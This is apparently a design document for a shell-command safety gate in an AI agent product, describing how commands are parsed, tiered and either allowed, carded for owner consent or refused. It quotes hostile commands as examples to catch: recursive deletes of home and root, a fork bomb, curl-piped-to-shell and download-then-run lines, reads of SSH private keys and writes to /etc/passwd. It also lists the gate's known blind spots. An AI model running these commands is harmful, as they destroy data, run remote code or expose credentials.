# The shell gate

`solus/shellgate/` reads one shell command with the shell's own grammar and
answers with the effect. `risk.classify_shell` calls it last, through
`shellgate.raise_tier`, so every path that already asks the tier question gets
it: the front turn, the task path and `start_command`.

## Three answers

- **allow** - provably boring (the read-only allowlist), or ordinary work the
  sandbox holds.
- **ask** - the structure cannot be read: code built at run time, a program
  named by a variable, a command the parser could not finish, a program that
  builds its own command from input. The owner gets a card.
- **refuse** - the effect is provable and destructive, and the reason says
  what would happen to the machine.

## How that lands on the existing tiers

| gate answer | rule | tier |
| --- | --- | --- |
| refuse | catastrophic-delete, raw-disk-op, fork-bomb, permission-change | `block` |
| refuse | fetch-to-exec, privilege-escalation, system-control, outside-workspace-write | `high` |
| ask | opaque-code, dynamic-command, parse-error, command-runner, outside-script, unknown-target, find-delete, sensitive-read | `consent` |
| ask | anything else | `high` |
| allow | - | no opinion |

**It may only raise a tier.** The tier table pins `echo 'rm -rf ~'` at `high`
on purpose ("stays a card and never a refusal", `tests/test_risk.py`), and a
port that removes a card the product means to show is a policy change nobody
asked for. `raise_tier(..., allow_downgrade=True)` exists for that change if
the owner ever asks; nothing passes it today.

A gate that raises an exception returns `consent` (asked, never remembered). A
box without the parser returns the old tier unchanged: a missing dependency
must not card every command.

## What it reads that the tiers cannot

- wrappers: `env -i T=/tmp sudo -u root rm -rf /` is `rm` with `-rf` and `/`;
- `cd` across `&&`: `cd /etc && echo x > passwd` writes `/etc/passwd`;
- pipelines and substitutions: `curl ... | sh`, `sh -c "$(curl ...)"`,
  `eval "$(curl ...)"`;
- scripts it runs directly: `bash -c '...'`, `bash <<EOF`, a literal `eval`,
  three levels deep;
- function bodies: `:(){ :|:& };:` is a function that pipes itself into
  itself.

## Resolving a literal substitution

`bash -c "$(echo 'rm -rf ~')"` builds its script at run time - but echo with
literal arguments prints a fixed string, and the shell hands exactly that
string to bash. `shellgate/substitute.py` models that: a single `echo` or
`printf` with literal arguments, `%s` / `%b` / `%%` only, the backslash
escapes `-e` honours, and `\xNN` / `\NNN`. The output is read as the script
it becomes, bounded to the same three levels as `bash -c`.

Everything else stays a question: `$(cat f)`, a pipe, a variable, `%d`, a
width, text around the substitution. The corpus asserts the three shapes that
used to depend on the tier table now refuse *from the gate*, and a test with
the resolver switched off asserts they fall back to a card - so the proof is
of the resolver, not of the pin.

## Pinned decisions, and what would make one wrong

The tier table pins these on purpose. The gate agrees or stays silent; where
it would have disagreed, it does not, and the reason is here so a later change
can see what it would be trading.

| Pinned decision | Pin | Gate would say | What happens to him | Would be wrong if |
| --- | --- | --- | --- | --- |
| `rm -rf .`, `rm -rf ./*`, `rm -rf *` | medium: no card in smart mode | a card ("deletes everything in your workspace") | the whole working folder goes: `out/`, the agent's files, its checkpoints. His own documents are not there | `out/` ever holds the only copy of a deliverable he asked for, or the phone profile mounts his own folders inside the workspace |
| `echo 'rm -rf ~'`, `echo "rm -rf ~"`, `grep 'rm -rf ~' notes.txt` | high: a card | allow, read-only | one tap on a command that cannot delete anything | he says the cards on quoted text are noise - then `raise_tier(..., allow_downgrade=True)` is the switch, and it only touches proven read-only commands |
| `env`, `printenv` | not LOW | was known-safe; fixed 12-18, now no opinion | printing the environment is not a boring read: it holds his provider keys | never, unless the environment held no secrets |
| `find . -name x` | not LOW | low, read-only | nothing: low and medium both run with no card in smart mode | manual mode becomes his default and he wants reads silent |
| `sudo ls`, `sudo -u bob ls -la` | consent: asked, no standing rule | high: a card a standing rule could cover | identical today; a tie keeps the pin | he wants a standing "always" for one exact sudo command he repeats |
| `cat ~/.ssh/id_rsa` and the same class | high | consent | identical: a card either way, and protected files are re-carded every time | nothing - the pin is already the stricter label |
| `bash -c "$(echo 'rm -rf ~')"`, the printf-hex form, `eval "$(echo ...)"` | block | now also block, from the gate's own resolver | the script it would run is read and refused | the resolver is removed or relaxed - then these drop to a card, which is why a test reds that direction |

## What it does not catch

`shellgate.BLIND_SPOTS`, and the same list in the README of this module:

- literal code handed to an interpreter (`python -c`, `node -e`) is not read;
  the sandbox holds it and the path gate sees the paths it names. Code built
  at run time is asked about;
- a program named by a variable, `eval "$X"`;
- a literal pipeline source (`echo '...' | bash`) is not resolved into the
  script; only the substitution form is;
- commands in different statements: `curl -o f https://x && bash f`;
- network traffic;
- symlinks and races: containment is bubblewrap's job;
- a script run as a file (`bash setup.sh`) unless a loader is supplied.

## The corpus

`solus/shellgate/corpus.json` - 165 commands, each with the verdict it must
get, the rule that must fire, and the words its reason must contain. A change
that loosens the gate breaks a named case.

```
python3 -m pytest tests/test_shellgate_corpus.py -q
```

The same file also pins the integration: the commands that used to run with no
card in smart mode, the commands the table pins and that must not move, the
blocks that must stay blocks, and the two failure modes above.
